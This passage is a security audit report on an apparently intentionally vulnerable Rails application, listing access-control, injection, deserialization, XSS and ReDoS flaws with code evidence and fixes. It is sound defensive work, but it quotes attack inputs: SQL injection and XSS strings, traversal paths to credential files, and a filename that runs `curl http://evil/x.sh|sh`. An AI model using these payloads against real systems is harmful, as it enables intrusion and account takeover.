
## Dockerfile

### [MEDIUM] Container runs as root (no USER directive)
- **File**: `Dockerfile:9`
- **CWE**: CWE-250
- **Evidence**:
```
ADD . /myapp
```
- **Explanation**: The image never switches away from the default `root` user (there is no `RUN useradd …` / `USER …` instruction anywhere in the build). Every process in the container — including the Ruby application, any `bundle exec` worker, and any gem/native extension code — executes with UID 0. If an attacker achieves code execution through an application flaw (RCE, deserialization, template injection, a malicious gem or a compromised dependency pulled in by `bundle install`), they immediately hold root privileges inside the container. This materially raises the impact of that compromise: they can modify application code and installed gems that are bind-mounted or volume-mounted, write to any host path mounted with root-writable permissions (e.g. `/myapp` on a Docker volume), tamper with cron/init artifacts, read secrets mounted into the container, and exploit any kernel or runtime misconfiguration (writable cgroup, dangerous capability, `--privileged`, mounted docker socket) to escape to the host. The standard hardening is to create an unprivileged account and drop privileges, e.g. `RUN useradd -m -u 10001 appuser` followed by `USER appuser` after all build steps.

## app/controllers/admin_controller.rb

### [CRITICAL] Broken Access Control – admin check bypassed by supplying `admin_id=1`
- **File**: `app/controllers/admin_controller.rb:3`
- **CWE**: CWE-863
- **Evidence**:
```ruby
   before_action :administrative, if: :admin_param, except: [:get_user]
...
  def admin_param
    params[:admin_id] != "1"
  end
```
- **Explanation**: The `administrative` authorization filter is skipped whenever the attacker-supplied request parameter `admin_id` equals the string `"1"`. Any authenticated (non-privileged) user can therefore reach `dashboard`, `analytics`, `get_all_users`, `update_user` and `delete_user` simply by adding `admin_id=1` to the request. Because `admin_id` is also the record identifier used by `update_user`/`delete_user`, this single parameter simultaneously disables the check *and* selects the super-admin record (id = 1), letting a low-privileged user overwrite the admin account (including its password/email via the mass-assignment flaw below) or destroy it outright, plus enumerate all users through `get_all_users`. The filter should compare against `current_user.id` / role, never against a client-controlled value.

### [HIGH] Mass Assignment – `to_unsafe_h` used to update arbitrary user attributes
- **File**: `app/controllers/admin_controller.rb:39`
- **CWE**: CWE-915
- **Evidence**:
```ruby
      user_params = params[:user].to_unsafe_h if params[:user].respond_to?(:to_unsafe_h)
      user_params ||= params[:user]

      # Filter out password fields if blank to avoid validation errors
      filtered_params = user_params.reject { |k, v| (k == "password" || k == "password_confirmation") && v.blank? }

      user.update(filtered_params)
```
- **Explanation**: `to_unsafe_h` deliberately defeats Rails strong parameters, and the only filtering applied is dropping *blank* password fields. Every attribute the `User` model persists (`admin`, `role`, `email`, `password`, `password_digest`, `admin_id`, verification/token columns, etc.) is writable from the request body. Combined with the `admin_id=1` authorization bypass, an unprivileged attacker can set `user[password]=...` (or `user[admin]=true`) on the target record and take over / elevate to the administrator account; even for a legitimate admin this permits changing privileged flags and security-critical fields that were never meant to be user-writable. Use `params.require(:user).permit(:email, ...)` with an explicit allow-list.

### [HIGH] SQL Injection – attacker-controlled parameter keys interpolated into the analytics query
- **File**: `app/controllers/admin_controller.rb:13`
- **CWE**: CWE-89
- **Evidence**:
```ruby
    if params[:field].nil?
      fields = "*"
    else
      fields = custom_fields.join(",")
    end

    if params[:ip]
      @analytics = Analytics.hits_by_ip(params[:ip], fields)
```
```ruby
  def custom_fields
    params.require(:field).keys
  end
```
- **Explanation**: `custom_fields` takes the *keys* of the `field` parameter — i.e. raw attacker-controlled strings from the query string/body (e.g. `?field[*][1]=1` or `?field[1)=;DROP...--][x]=1`) — joins them with commas and passes the resulting string as the projection to `Analytics.hits_by_ip`. Column-name lists cannot be bound as prepared-statement parameters, so this string is concatenated into the generated SQL (ActiveRecord `select`/`pluck`/`order` with a `String` argument does not escape or validate identifiers). An attacker can break out of the SELECT list to run arbitrary subqueries, read other tables (credentials, secrets) or use time-based payloads to exfiltrate data. Identifiers must be validated against an allow-list (`User.column_names.include?`) or mapped from a fixed set. This endpoint is reachable by any user because of the `admin_id=1` filter bypass above.

### [MEDIUM] Missing Function-Level Authorization / IDOR on `get_user`
- **File**: `app/controllers/admin_controller.rb:27`
- **CWE**: CWE-639
- **Evidence**:
```ruby
  before_action :administrative, if: :admin_param, except: [:get_user]
...
  def get_user
    @user = User.find_by_id(params[:admin_id].to_s)
    arr = ["true", "false"]
    @admin_select = @user.admin ? arr : arr.reverse
  end
```
- **Explanation**: `get_user` is explicitly exempted from the `administrative` filter and performs no ownership or role check of its own. The user record is chosen purely from the client-supplied `admin_id`, so any authenticated user can enumerate the ID space and view any other account's details (and whether that account holds the admin flag) through the rendered view. Replace with `Current.user`-scoped lookup or an authorization check (`authorize @user`).

## app/controllers/api/v1/mobile_controller.rb

### [CRITICAL] Unauthenticated arbitrary model reflection via `constantize` on user input
- **File**: `app/controllers/api/v1/mobile_controller.rb:10` (and `:17`)
- **CWE**: CWE-470
- **Evidence**:
```ruby
  def show
    if params[:class]
      model = params[:class].classify.constantize
      respond_with model.find(params[:id]).to_json
    end
  end

  def index
    if params[:class]
      model = params[:class].classify.constantize
      respond_with model.all.to_json
    else
      respond_with nil.to_json
    end
  end
```
- **Explanation**: The class name is taken verbatim from the request (`params[:class]`) and resolved to a Ruby constant with `classify.constantize` — there is no allow‑list of exposed models. Because the controller also calls `skip_before_action :authenticated`, any anonymous network client can request `GET /api/v1/mobile?class=user` (or `admin`, `account`, `api_token`, `session`, `credential`, ...) to dump every row of **any** ActiveRecord model in the application, and `GET /api/v1/mobile?class=user&id=1` to read an arbitrary single record. Serialized output typically leaks password/digest hashes, API keys, PII and internal identifiers. An attacker can also point `class` at non‑persistence constants (e.g. `class=ActiveJob::Base`, `class=Rails%2FApplication`) where `.all`/`.find` is undefined, raising 500s / triggering unexpected class methods — a trivial remote DoS and a route into other unsafe class-level behaviour.

### [CRITICAL] Authentication globally disabled for the API controller
- **File**: `app/controllers/api/v1/mobile_controller.rb:3`
- **CWE**: CWE-306
- **Evidence**:
```ruby
class Api::V1::MobileController < ApplicationController
  skip_before_action :authenticated
```
- **Explanation**: The `authenticated` before_action is skipped for the whole controller and no replacement authentication/authorization filter (token check, Devise/Warden authentication, Pundit/CanCan policy check, scoping to the current user) is installed. Combined with the attacker-controlled `class` parameter this exposes the entire data layer to unauthenticated callers: there is no identity check and therefore no way to scope `model.all` to the requesting user's own records (broken object-level authorization). Any internet client can enumerate and read all application data.

### [HIGH] Client-controllable "is mobile" authorization gate (User-Agent / session spoofing)
- **File**: `app/controllers/api/v1/mobile_controller.rb:26`
- **CWE**: CWE-863
- **Evidence**:
```ruby
  def mobile_request?
    if session[:mobile_param]
      session[:mobile_param] == "1"
    else
      request.user_agent =~ /ios|android/i
    end
  end
```
- **Explanation**: The only access gate on this controller is a heuristic that the attacker fully controls. `request.user_agent` is a client-supplied header, so sending `User-Agent: android` (or `curl -A ios`) makes any request qualify as "mobile" — the check provides no security value. Additionally, if `session[:mobile_param]` is populated anywhere from request parameters (the common `before_filter { session[:mobile_param] = params[:mobile] }` pattern), an attacker can set the session value directly, and because the value is stored in the session it persists across requests. Any "mobile-only" restriction implied here is therefore bypassable, widening the exposure of the unauthenticated `constantize` endpoints.

## app/controllers/application_controller.rb

### [HIGH] Cross-Site Request Forgery protection globally disabled
- **File**: `app/controllers/application_controller.rb:9`
- **CWE**: CWE-352
- **Evidence**:
```
  # Our security guy keep talking about sea-surfing, cool story bro.
  # Prevent CSRF attacks by raising an exception.
  # For APIs, you may want to use :null_session instead.
  #protect_from_forgery with: :exception
```
- **Explanation**: `ApplicationController` is the parent of every controller, and the only CSRF guard in the application is commented out. Every state-changing request (creating/updating retirement, time-off, work-info, performance records, admin actions) is therefore fully forgeable. Because the victim is identified by a persistent cookie (`cookies[:auth_token]`) and/or session cookie, an attacker only needs the victim to be logged in: a page they visit anywhere in the internet can auto-submit a form (or `<img>`/`fetch` with form-encoded body) to any mutating route and perform actions as the victim, including changing account credentials/e-mail (full account takeover) or performing admin actions against an admin visitor. The comment itself shows the control was deliberately removed, so there is no compensating protection.

### [HIGH] `sanitize_font` helper performs no sanitization (Stored XSS)
- **File**: `app/controllers/application_controller.rb:58`
- **CWE**: CWE-79
- **Evidence**:
```
  def sanitize_font(css)
    css
  end
```
- **Explanation**: This helper is explicitly exposed to views (`helper_method :current_user, :is_admin?, :sanitize_font`) and is the application's declared "sanitizer" for user-controlled CSS/font values. It simply returns its argument unchanged, so any view that renders a user-supplied font/CSS string through it emits attacker-controlled data into the page unescaped. An attacker submits a payload such as `x'; } body{background:url(javascript:alert(1))} .` (CSS injection) or, when the value lands in an HTML/attribute context, `"><img src=x onerror=alert(document.cookie)>`, which executes in the browsers of every user (including admins) who views the record — enabling session/`auth_token` theft and forced actions. A no-op function behind a `sanitize_*` name is a protection-mechanism failure, not a hardening nit: the code is written on the assumption that sanitization occurs.

### [HIGH] Host header injection into ActionMailer default URL options (password-reset poisoning / account takeover)
- **File**: `app/controllers/application_controller.rb:15`
- **CWE**: CWE-20
- **Evidence**:
```
    def mailer_options
      ActionMailer::Base.default_url_options[:protocol] = request.protocol
      ActionMailer::Base.default_url_options[:host]     = request.host_with_port
    end
```
- **Explanation**: The `Host` header of the incoming request is copied verbatim into the *global* `ActionMailer::Base.default_url_options` hash (unless `ActionDispatch::HostAuthorization` is explicitly configured to whitelist hosts, which is not visible here). When a victim is tricked into triggering a mail-sending flow through a request whose `Host` header is attacker-controlled — non-browser clients, mobile apps, cache/proxy misconfiguration, `X-Forwarded-Host` handling behind a permissive reverse proxy, or a subdomain takeover — all generated links (password reset, e-mail confirmation, invitation) point to the attacker's domain. The victim clicks the legitimately-branded reset link and hands the attacker the token, yielding full account takeover. Writing to global mailer state also makes every other mail path inherit the poisoned host.

### [MEDIUM] Authentication fallback matches users with an empty `auth_token`
- **File**: `app/controllers/application_controller.rb:20`
- **CWE**: CWE-287
- **Evidence**:
```
    def current_user
      @current_user ||= (
        User.find_by(auth_token: cookies[:auth_token].to_s) ||
        User.find_by(id: session[:user_id].to_s)
      )
    end
```
- **Explanation**: `cookies[:auth_token].to_s` turns a missing/blank cookie into the empty string, so the lookup becomes `User.find_by(auth_token: "")`. Any user record whose `auth_token` column is an empty string (e.g. the column default is `''`, or a user created/imported/registered before a token was ever generated, or a user whose token was cleared on deactivation) is returned as the authenticated `current_user` for *any* anonymous visitor — complete authentication bypass without credentials. Additionally, the token is compared by a plain indexed SQL equality (non-constant-time) and stored/compared in cleartext, so a leaked DB read yields instantly usable tokens; tokens should be high-entropy, hashed at rest, expire, and be invalidated/rotated on login and logout (nothing here rotates them, and `reset_session` is only called on the unauthenticated path).

## app/controllers/benefit_forms_controller.rb

### [CRITICAL] Path traversal / arbitrary file disclosure in `download`
- **File**: `app/controllers/benefit_forms_controller.rb:11`
- **CWE**: CWE-22
- **Evidence**:
```ruby
  def download
    begin
      path = params[:name]
      file = params[:type].constantize.new(path)
      send_file file, disposition: "attachment"
```
- **Explanation**: `params[:name]` is taken straight from the request and handed to an object that is then streamed back with `send_file`, with no canonicalization, no `File.expand_path` containment check and no restriction to the intended data directory. An attacker supplies an absolute or relative-traversal path (`?name=../../../../etc/passwd`, `?name=/etc/shadow`, `?name=config/database.yml`, `?name=config/master.key`, or any other tenant's uploaded documents). Because `params[:type]` is also attacker controlled, they can pick a class whose `new` returns a path/File-like object (see next finding, e.g. `type=File`), so the traversal is trivially reachable. Impact: full read of any file the Rails process can read — source code, DB credentials, `master.key`/secret keys (enabling further RCE via decrypted credentials), and other users' benefit forms.

### [HIGH] Unsafe reflection: arbitrary class instantiation from user input
- **File**: `app/controllers/benefit_forms_controller.rb:12`
- **CWE**: CWE-470
- **Evidence**:
```ruby
      file = params[:type].constantize.new(path)
```
- **Explanation**: `constantize` resolves an arbitrary Ruby constant name supplied by the attacker. The attacker can instantiate any constant reachable from the app (`type=File`, `type=ActionDispatch::Http::UploadedFile`, `type=Tempfile`, `type=OpenStruct`, or any internal class such as models/services), then that object is passed to `send_file`. This is the primitive that turns the adjacent traversal into a reliable arbitrary-file-read (`type=File&name=../../../../config/secrets.yml`), and it can additionally invoke arbitrary constructor side effects (file/network handle creation, `Tempfile` allocation for DoS) for any class the attacker names. No allowlist of permitted types is enforced.

### [HIGH] Uploaded documents written to web-public `public/data` with no access control
- **File**: `app/controllers/benefit_forms_controller.rb:70`
- **CWE**: CWE-552
- **Evidence**:
```ruby
  def load_uploaded_files
    data_path = Rails.root.join("public", "data")
    @uploaded_files = Dir.glob("#{data_path}/*").reject { |f| File.directory?(f) || File.basename(f) == '.gitkeep' }.map do |file|
```
- **Explanation**: The application stores user-uploaded benefit forms (and treats that directory as its data store) inside `public/data`. Anything under `public/` is served statically by the web server (nginx/Apache/WEBrick) and, in most deployments, by any asset/host routing rule, so the files are retrievable by unauthenticated users directly via `https://host/data/<filename>` — completely bypassing the controller and any `before_action` authentication. The listing is also not scoped per user (`Dir.glob` over the whole directory, and `download` performs no ownership check), so every authenticated user can enumerate and pull every other user's documents. Benefit forms typically contain PII/SSN/medical or financial data, so this is a direct confidential-data exposure and an IDOR.

### [MEDIUM] Unrestricted file upload: only the attacker-supplied filename is validated
- **File**: `app/controllers/benefit_forms_controller.rb:36`
- **CWE**: CWE-434
- **Evidence**:
```ruby
    # Validate file type
    allowed_extensions = %w[.pdf .doc .docx .jpg .jpeg .png]
    file_extension = File.extname(file.original_filename).downcase

    unless allowed_extensions.include?(file_extension)
```
- **Explanation**: The "validation" is a string check on `file.original_filename`, which is fully attacker-controlled and carries no information about actual content. There is no check of the uploaded MIME type, no magic-byte/sniffing check, and no sanitisation of the filename before it is persisted (`Benefits.save(file, ...)`). An attacker can therefore store arbitrary content — active content (HTML/SVG/JS), a polyglot payload, or a filename containing path separators/control characters/`..` segments — under a benign `.png`/`.pdf` name. Because those files live under the web root (previous finding), any stored active content or traversal-carrying name is delivered to victims from the app's own origin, enabling stored XSS / credential theft, and in the worst case writing outside the intended directory. The reflected `file_extension` and `file.original_filename` values in the flash messages are also attacker-supplied strings echoed back to the page.

## app/controllers/password_resets_controller.rb

### [CRITICAL] Insecure Deserialization of User-Controlled Input (RCE via `Marshal.load`)
- **File**: `app/controllers/password_resets_controller.rb:6`
- **CWE**: CWE-502
- **Evidence**:
```ruby
    user = Marshal.load(Base64.decode64(params[:user])) unless params[:user].nil?
```
- **Explanation**: The `reset_password` action takes the raw `user` request parameter, Base64-decodes it and feeds it directly to `Marshal.load`. `Marshal` restores arbitrary Ruby object graphs and will call methods such as `init_with`, `marshal_load`, `to_s`, etc. on attacker-supplied objects during deserialization. An attacker (this endpoint is explicitly unauthenticated via `skip_before_action :authenticated`) can craft a gadget chain (e.g. using `Gem::SpecFetcher`/`ActiveSupport` chains, or `Psych`-free chains available in the app's dependency set) embedded in the Base64 blob and achieve remote code execution on the server, plus trivial denial-of-service by feeding malformed data. Any value the app puts into this parameter is attacker-controllable, so the fix is to never serialize/deserialize objects — carry only a signed, non-expiring-reset token (e.g. `SecureRandom` value stored server-side, or `ActiveSupport::MessageVerifier` with an intended-user check) and re-load the `User` by primary key.

### [CRITICAL] Predictable Password-Reset Token (MD5 of email, no secret, no expiry) allows full account takeover
- **File**: `app/controllers/password_resets_controller.rb:47`
- **CWE**: CWE-330
- **Evidence**:
```ruby
    def generate_token(id, email)
      hash = Digest::MD5.hexdigest(email)
      "#{id}-#{hash}"
    end
```
and

```ruby
    def is_valid?(token)
      if token =~ /(?<user>\d+)-(?<email_hash>[A-Z0-9]{32})/i

        # Fetch the user by their id, and hash their email address
        @user = User.find_by(id: $~[:user])
        email = Digest::MD5.hexdigest(@user.email)

        # Compare and validate our hashes
        return true if email == $~[:email_hash]
      end
    end
```
- **Explanation**: The "token" is a stateless, deterministic string built only from the record id and `MD5(email)`. There is no server-side secret (no HMAC key), no randomness, no single-use nonce, and no expiry — the same token is valid forever and is never invalidated after use. Anyone who knows a victim's email address (which is frequently public, in a shared mailing list, in a data breach, or guessable as `first.last@company.com`) and their numeric user id (ids start at 1 and are enumerable) can compute a valid token offline: `1-<md5("victim@example.com")>`. Submitting that token to `confirm_token` passes validation and renders the reset form, after which the attacker sets a new password for the victim — complete account takeover of every user in the system. Additionally, the token is not tied to the requesting session or the originating email request. The token must be a cryptographically random, single-use value (`SecureRandom.urlsafe_base64`) stored hashed in the database with a short expiry, or at minimum an HMAC with a server secret bound to the user id plus a random `reset_sent_at`/nonce; also use a constant-time comparison (`SecureMessage#compare_by_digest`) instead of `==`.

### [HIGH] Reflected Cross-Site Scripting via `html_safe` on unsanitized parameter in flash message
- **File**: `app/controllers/password_resets_controller.rb:36`
- **CWE**: CWE-79
- **Evidence**:
```ruby
        flash[:error] = "There was an issue sending password reset email to #{params[:email]}".html_safe unless params[:email].nil?
```
- **Explanation**: The attacker-supplied `email` parameter is interpolated into a string and then explicitly marked `html_safe`, which disables Rails' automatic HTML escaping. When the flash message is rendered in the layout (e.g. `<%= flash[:error] %>`), the browser interprets it as markup. A link such as `?email=<img src=x onerror=/*...*/>` (or `<script>`/SVG payload) executes JavaScript in the victim's origin, enabling session/CSRF-token theft, forced state-changing requests, and phishing on the forgot-password page. The `.html_safe` call serves no purpose here — it should simply be removed so the value is escaped like the equivalent `flash[:success]` assignment on line 33.

### [LOW] Unhandled Nil User Causes Uncaught Exception on Attacker-Controlled Token
- **File**: `app/controllers/password_resets_controller.rb:56`
- **CWE**: CWE-754
- **Evidence**:
```ruby
        @user = User.find_by(id: $~[:user])
        email = Digest::MD5.hexdigest(@user.email)
```
- **Explanation**: `find_by` returns `nil` for any well-formed but non-existent id (e.g. `confirm_token?token=99999999-0123456789abcdef0123456789abcdef`), so the subsequent `.email` raises `NoMethodError`. Because this endpoint is unauthenticated, an unauthenticated attacker can trivially trigger repeated 500 errors / noisy error logs (and, depending on error handling, service degradation), and the differing failure modes aid token/id enumeration. Guard with `@user&.email` and treat a missing user as an invalid token.

## app/controllers/pay_controller.rb

### [HIGH] Broken access control / IDOR allows deleting any Pay record
- **File**: `app/controllers/pay_controller.rb:29`
- **CWE**: CWE-639
- **Evidence**:
```ruby
  def destroy
    pay = Pay.find_by_id(params[:id])
    if pay.present? and pay.destroy
      flash[:success] = "Successfully Deleted Entry"
```
- **Explanation**: The record is looked up solely by the user-supplied `params[:id]` with no scoping to `current_user` (e.g. `current_user.pay` or `Pay.find_by(id: params[:id], user_id: current_user.id)`). Any authenticated user can enumerate/submit another user's Pay record id and destroy their direct-deposit/bank account configuration, causing denial of service against the victim's payout setup and potential financial misdirection. There is no ownership verification and no authorization guard beyond the controller-level login check.

### [HIGH] Unauthenticated decryption oracle exposes plaintext bank account numbers
- **File**: `app/controllers/pay_controller.rb:39`
- **CWE**: CWE-200
- **Evidence**:
```ruby
  def decrypted_bank_acct_num
    decrypted = Encryption.decrypt_sensitive_value(params[:value_to_decrypt])
    respond_to do |format|
      format.json { render json: {account_num: decrypted || "No Data" } }
    end
  end
```
- **Explanation**: This action turns the application's secret key into a publicly callable decryption service. An attacker does not need to own any ciphertext: they can feed in any stored value — e.g. the `bank_account_num` ciphertext returned to *any* user by `#show` (`current_user.pay.as_json`) — and receive the plaintext account/routing number, defeating the at-rest encryption of the sensitive financial data. Because the caller controls the input blob entirely, it also acts as a cryptographic oracle: if the underlying cipher is deterministic/ECB or lacks an AEAD/MAC check (a common pattern for `decrypt_sensitive_value` helpers), the attacker can decrypt by cut-and-paste of ciphertext blocks or by bit-flipping/truncated-ciphertext attacks and recover or tamper with other users' payment data. This endpoint should be removed or restricted to authorized lookups of the caller's own record with integrity verification.

## app/controllers/sessions_controller.rb

### [MEDIUM] Open Redirect via user-controlled `url` parameter after login
- **File**: `app/controllers/sessions_controller.rb:12`
- **CWE**: CWE-601
- **Evidence**:
```ruby
  def create
    path = params[:url].present? ? params[:url] : home_dashboard_index_path
    begin
      # Normalize the email address, why not
      user = User.authenticate(params[:email].to_s.strip.downcase, params[:password])
    rescue RuntimeError => e
      # don't do ANYTHING
    end

    if user
      if params[:remember_me]
        cookies.permanent[:auth_token] = user.auth_token
      else
        session[:user_id] = user.id
      end
      redirect_to path
```
- **Explanation**: The post-login redirect target is taken verbatim from the request parameter `params[:url]` with no validation against an allowlist or a check that the value is a local, relative path. Rails' `redirect_to` happily emits an absolute URL, so an attacker can send a victim a link such as `https://app.example.com/login?url=https://evil.example/phish` (or the protocol-relative form `?url=//evil.example/phish`). The victim authenticates on the real site and is then immediately redirected to the attacker-controlled origin, which can serve a convincing replica of the dashboard/login page to harvest credentials, MFA codes, or trick the user into performing follow-up actions. Because the redirect happens right after a successful authentication, it is a highly trusted context for phishing, and it can also be used to bounce users off the domain with the site's apparent endorsement. The same unvalidated parameter is stored in `@url` in `new` (line 7), which is the value echoed back into the login form, so the attacker-supplied destination is also visible on the page the victim is shown. The fix is to only accept relative paths (e.g. reject anything matching `%r{\A//|^[a-z]+:}i`, or resolve and verify the URL is on the same host) or map the parameter through a fixed allowlist of internal route names.

## app/controllers/tutorials_controller.rb

### [HIGH] Regular Expression Denial of Service (ReDoS) in unauthenticated username validation
- **File**: `app/controllers/tutorials_controller.rb:57`
- **CWE**: CWE-1333
- **Evidence**:
```ruby
    def redos_username
      username = params[:username]

      # EXTREMELY VULNERABLE: Nested quantifiers (a+)+
      # This is the canonical ReDoS example
      username_pattern = /^(a+)+$/

      begin
        start_time = Time.now
        is_valid = username =~ username_pattern
```
- **Explanation**: The action is reachable without authentication (see `skip_before_action :authenticated` on line 4) and runs the nested-quantifier pattern `^(a+)+$` against attacker-supplied input with no length limit. For a non-matching input consisting of ~30 characters (`"a" * 30 + "!"`) the regex engine performs an exponential number of backtracking steps (2^n), pinning a Puma worker thread in pure Ruby/C regex backtracking. A handful of concurrent requests are enough to exhaust the entire server thread pool and take the whole application offline, even with `Regexp.timeout` configured — because the timeout only fires after the budget is already burned, per request, per worker. An anonymous attacker can therefore achieve full denial of service with a few HTTP GET/POST requests. Fix: use an atomic/linear pattern such as `/\Aa+\z/` and cap input length before matching.

### [MEDIUM] Regular Expression Denial of Service (ReDoS) in unauthenticated email validation
- **File**: `app/controllers/tutorials_controller.rb:23`
- **CWE**: CWE-1333
- **Evidence**:
```ruby
      email_pattern = /^([a-zA-Z0-9_\-\.]+)@((\[[0-9]{1,3}\.[0-9]{1,3}\.[0-9]{1,3}\.)|(([a-zA-Z0-9\-]+\.)+))([a-zA-Z]{2,4}|[0-9]{1,3})(\]?)$/
```
- **Explanation**: This is the classic "bad" email regex containing overlapping character classes plus a nested quantifier (`([a-zA-Z0-9\-]+\.)+`). Input that satisfies the leading `([a-zA-Z0-9_\-\.]+)@` part and the domain repetition but never reaches a valid end anchor (e.g. a long string of the form `aaaa....aaaa` / repeated `a.a.a.a` segments with no valid TLD) triggers catastrophic backtracking with exponential time complexity. The action is unauthenticated and does not bound `params[:email]` length, so an anonymous attacker can repeatedly submit crafted strings to burn CPU in every worker and cause a denial of service. Use `URI::MailTo::EMAIL_REGEXP` (as done in `redos_email_safe`), a validator gem, or a length-limited linear pattern.

### [MEDIUM] Missing Authentication on TutorialsController exposes resource-exhaustion endpoints
- **File**: `app/controllers/tutorials_controller.rb:4`
- **CWE**: CWE-306
- **Evidence**:
```ruby
  skip_before_action :has_info
  skip_before_action :authenticated
```
- **Explanation**: The whole controller bypasses the application's authentication filter, so every action below (`redos_email`, `redos_username`, `redos_email_safe`, `supply_chain`, `check_dependencies`) is anonymously reachable. This is what turns the ReDoS patterns above into a remotely triggerable, zero-credential denial-of-service: any unauthenticated internet client can drive unbounded CPU-consuming regex matching and force `Regexp::TimeoutError` responses, degrading or halting the service for all users. It also discloses internal dependency/CVE review data (`supply_chain`, `check_dependencies`) that should not be enumerated by anonymous users. Restrict the controller to authenticated (and ideally admin-only) sessions, or remove the demo endpoints from production entirely.

### [LOW] Internal exception details returned to the client
- **File**: `app/controllers/tutorials_controller.rb:189`
- **CWE**: CWE-209
- **Evidence**:
```ruby
      rescue => e
        render json: { error: e.message }, status: :internal_server_error
      end
```
- **Explanation**: The bare rescue serializes the raw exception message into the HTTP response. Should any failure occur while producing this response (e.g. missing constant, missing template/file, or an unexpected `NameError`/`LoadError` from the surrounding code), the message leaks internal class names, gem/constant paths and filesystem paths to an unauthenticated caller, aiding further exploitation. Log the exception server-side and return a generic error body to the client.

## app/controllers/users_controller.rb

### [CRITICAL] SQL Injection in user lookup
- **File**: `app/controllers/users_controller.rb:29`
- **CWE**: CWE-89
- **Evidence**:
```ruby
    user = User.where("id = '#{params[:user][:id]}'")[0]
```
- **Explanation**: The `id` parameter from the request is interpolated directly into a raw SQL fragment. An attacker (any authenticated user, since `authenticated` only gates login, not authorization) can send `user[id]=1' OR '1'='1` or subquery/UNION payloads to read arbitrary data from the database, and — depending on the adapter/stack — use stacked statements or `pg_sleep`/boolean-blind techniques to exfiltrate password hashes, tokens and PII, or destroy data. Use `User.find_by(id: params[:user][:id])` instead.

### [CRITICAL] Broken access control (IDOR) — any user can modify any other account
- **File**: `app/controllers/users_controller.rb:29`
- **CWE**: CWE-639 (also CWE-862)
- **Evidence**:
```ruby
    user = User.where("id = '#{params[:user][:id]}'")[0]

    if user
      user.update(user_params_without_password)
```
- **Explanation**: `update` loads the record identified purely by the attacker-supplied `params[:user][:id]` and never compares it to `current_user.id` (the redirect on lines 38/43 uses `current_user.id`, which proves the developer knew the correct owner but never enforced it). There is no admin check either. Any logged-in user can POST to the update action with an arbitrary `user[id]` and overwrite that victim's email, name, password, and flags — a complete account takeover of every account in the system, including administrators.

### [CRITICAL] Mass assignment via `permit!` on public signup
- **File**: `app/controllers/users_controller.rb:50`
- **CWE**: CWE-915
- **Evidence**:
```ruby
  def user_params
    params.require(:user).permit!
  end
```
- **Explanation**: This strong-parameter blacklist is used by `create`, which is explicitly reachable without authentication (`skip_before_action :authenticated, only: [:new, :create]`, line 4). `permit!` allows an anonymous attacker to set *any* model attribute in the signup form — e.g. `user[admin]=true`, `user[role]=admin`, `user[confirmed]=true`, `user[id]=<existing>` — granting instant administrative privilege and bypassing any verification/activation workflow. Only the attributes the form legitimately needs (email, password, first_name, last_name) should be permitted.

### [HIGH] Privilege escalation through permitted `:admin` attribute in update
- **File**: `app/controllers/users_controller.rb:55`
- **CWE**: CWE-915
- **Evidence**:
```ruby
  # unpermitted attributes are ignored in production
  def user_params_without_password
    params.require(:user).permit(:email, :admin, :first_name, :last_name)
  end
```
- **Explanation**: The comment is incorrect — `:admin` *is* explicitly permitted, so `user.update(user_params_without_password)` writes the client-supplied value straight to the privileged column. Combined with the missing ownership check above, any user can send `user[admin]=1&user[id]=<own id>` and escalate to administrator, then use admin functions on the whole application. Sensitive authorization columns must never be mass-assignable.

### [HIGH] Password change without verifying the current password
- **File**: `app/controllers/users_controller.rb:33`
- **CWE**: CWE-620
- **Evidence**:
```ruby
        if params[:user][:password].present? && (params[:user][:password] == params[:user][:password_confirmation])
          user.password = params[:user][:password]
        end
```
- **Explanation**: The password is rotated based solely on two attacker-controlled parameters matching; no current-password verification and no session re-authentication is performed. An attacker with only a stolen/intercepted session cookie, an XSS-injected form submission, or a CSRF-style cross-site POST (no `protect_from_forgery`/token check is visible here) can silently replace the victim's password and lock them out permanently, defeating two-factor-style reliance on the password.

## app/controllers/work_info_controller.rb

### [HIGH] Insecure Direct Object Reference / Missing Authorization on User Work Info
- **File**: `app/controllers/work_info_controller.rb:4`
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key) — also CWE-862 (Missing Authorization)
- **Evidence**:
```ruby
  def index
    @user = User.find_by(id: params[:user_id])
    if !(@user) || @user.admin
      flash[:error] = "Sorry, no user with that user id exists"
      redirect_to home_dashboard_index_path
    end
  end
```
- **Explanation**: The action takes the record selector straight from the request (`params[:user_id]`) and loads the corresponding `User`, but it never verifies that the requester is allowed to see that record — there is no comparison against `current_user` (e.g. `@user != current_user`), no ownership/role policy, and no scoping query such as `current_user.work_infos` / `current_user.users`. Any caller who can reach `index` (an authenticated low-privilege user, and whoever is left unfiltered by `ApplicationController`'s `before_action`) can simply increment/replace `user_id` in the URL and render the `index` template for an arbitrary employee. Because `user_id` is a sequential primary key, the victim set is trivially enumerable, so an attacker can harvest every non-admin employee's work/employment information (job title, employer, dates, and whatever the view exposes) in bulk — a horizontal privilege escalation / PII disclosure bug. The only guard present (`@user.admin`) is a business rule that hides admin accounts; it provides no access control for regular users. Note also that `redirect_to` does not halt method execution, so if any code or rendering hook is added below this block it will still run for the unauthorized request. The fix is to authorize the loaded record against the session identity, e.g. `redirect_to home_dashboard_index_path and return unless @user && @user == current_user` (or restrict the query to records owned by `current_user`).

## app/models/benefits.rb

### [CRITICAL] OS Command Injection via user-controlled uploaded filename
- **File**: `app/models/benefits.rb:15`
- **CWE**: CWE-78
- **Evidence**:
```
  def self.make_backup(file, data_path, full_file_name)
    if File.exist?(full_file_name)
      silence_streams(STDERR) { system("cp #{full_file_name} #{data_path}/bak#{Time.zone.now.to_i}_#{file.original_filename}") }
    end
  end
```
- **Explanation**: `file.original_filename` is taken directly from the multipart upload's `Content-Disposition: filename="..."` header and is interpolated into a single-string `system` call. Because Ruby passes a single string to `system`, the command is executed via the shell (`/bin/sh -c`), so shell metacharacters in the filename are interpreted. An attacker who can upload (e.g. `benefits.sh`;`curl http://evil/x.sh|sh`;`.csv`, or one containing `$(...)` / backticks) gets arbitrary command execution with the privileges of the application server, leading to full host compromise and access to secrets/DB credentials. The `if File.exist?(full_file_name)` guard is bypassable simply by controlling the traversal target path (see the path-traversal issue) or by naming the file so both the written file and the payload exist. Fix: use the array form `system("cp", "--", full_file_name, dest)` (no shell), or better `FileUtils.cp`, and never trust `original_filename`.

### [CRITICAL] Path traversal / arbitrary file write via unsanitized upload filename
- **File**: `app/models/benefits.rb:6`
- **CWE**: CWE-22
- **Evidence**:
```
    data_path = Rails.root.join("public", "data")
    full_file_name = "#{data_path}/#{file.original_filename}"
    f = File.open(full_file_name, "wb+")
    f.write file.read
    f.close
```
